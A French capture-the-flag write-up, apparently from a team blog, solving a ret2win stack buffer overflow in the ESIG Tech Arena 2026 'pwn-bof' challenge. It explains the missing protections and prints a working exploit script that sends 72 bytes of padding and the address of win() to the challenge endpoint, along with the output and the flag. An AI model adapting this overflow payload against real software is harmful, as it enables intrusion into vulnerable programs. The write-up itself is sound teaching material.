---
title: "ESIG Tech Arena CTF 2026 : pwn-bof (ret2win)"
description: "Un buffer overflow sans canary ni PIE, droit vers une fonction win."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, pwn]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | ESIG Tech Arena CTF 2026 |
| **Catégorie** | Pwn |
| **Équipe** | Chibrax2000 |
| **Points** | 200 |
| **Cible** | `https://chal-22-pwn-bof.ctf.esig.tg` |
| **Flag** | `ESIGctf{b0f_r3t2w1n_s1mpl3}` |
| **Résolu par** | **Dooom** |

---

---

## 1. Reconnaissance

Le service simule un binaire vulnérable classique (`ret2win`), accessible via une passerelle HTTP plutôt qu'un socket brut :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-pwn-bof/image_3.png)
{: .shadow .rounded-10 }

```
POST /run
Body: octets bruts envoyés directement en stdin au binaire
```

L'absence de **canary** signifie qu'aucune valeur de contrôle ne détecte l'écrasement de la pile avant le retour de fonction. L'absence de **PIE** (Position Independent Executable) signifie que les adresses du binaire sont fixes à chaque exécution donc l'adresse de `win()` est connue et stable, pas besoin de la leak.

L'énoncé de la page fournissait un exemple de commande directement exploitable :

```python
python -c "import sys,requests;print(requests.post(URL+'/run',data=b'A'*72+(0x401236).to_bytes(8,'little')).text)"
```

## 2. Analyse du payload

- **`b'A'*72`** : padding qui comble le buffer vulnérable jusqu'à atteindre exactement l'emplacement de l'adresse de retour sauvegardée sur la pile (offset déterminé au préalable par fuzzing/pattern cyclique sur le binaire original, ou fourni directement ici).
- **`(0x401236).to_bytes(8, 'little')`** : l'adresse de la fonction `win()` dans le binaire, encodée en **little-endian sur 8 octets** (architecture x86-64). Comme le binaire est no-PIE, cette adresse est fixe et ne varie pas entre les exécutions.

**Principe (`ret2win`) :** en écrasant précisément l'adresse de retour sur la pile par l'adresse de `win()`, on détourne le flot d'exécution du programme : au lieu de retourner à l'appelant légitime, le `ret` saute directement dans `win()`, qui affiche généralement le flag.

## 3. Exploitation

```bash
python3 -c "
import requests
URL = 'https://chal-22-pwn-bof.ctf.esig.tg'
r = requests.post(URL+'/run', data=b'A'*72+(0x401236).to_bytes(8,'little'))
print(r.text)
"
```

**Réponse :**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-pwn-bof/image_4.png)
{: .shadow .rounded-10 }

```
=== Terminal d'acces coffre-fort ===
Entrez votre nom d'agent :
Nom inconnu.
ESIGctf{b0f_r3t2w1n_s1mpl3}
```

Le programme continue son exécution normale (demande du nom d'agent, message "Nom inconnu") puis exécute `win()`, qui imprime le flag.

## 4. Points clés à retenir

- **`ret2win`** est l'attaque de buffer overflow la plus simple : pas besoin de shellcode ni de leak d'adresse quand une fonction "gagnante" existe déjà dans le binaire et que celui-ci est no-PIE.
- **Déterminer l'offset exact** avant l'adresse de retour est l'étape généralement la plus longue en situation réelle (via `cyclic`/`cyclic_find` de pwntools, ou dichotomie manuelle) ici l'offset (72 octets) était donné directement dans l'exemple de l'énoncé.
- **No-PIE + pas de canary** = combinaison qui rend le `ret2win` trivial dès que l'offset et l'adresse cible sont connus, sans avoir besoin de contourner ASLR ou une protection de pile.
- **Little-endian sur x86-64** : toujours encoder les adresses avec `.to_bytes(8, 'little')` (ou `p64()` en pwntools) lors de la construction du payload.

## 5. Flag

```
ESIGctf{b0f_r3t2w1n_s1mpl3}
```

---

*Challenge résolu par **Dooom***
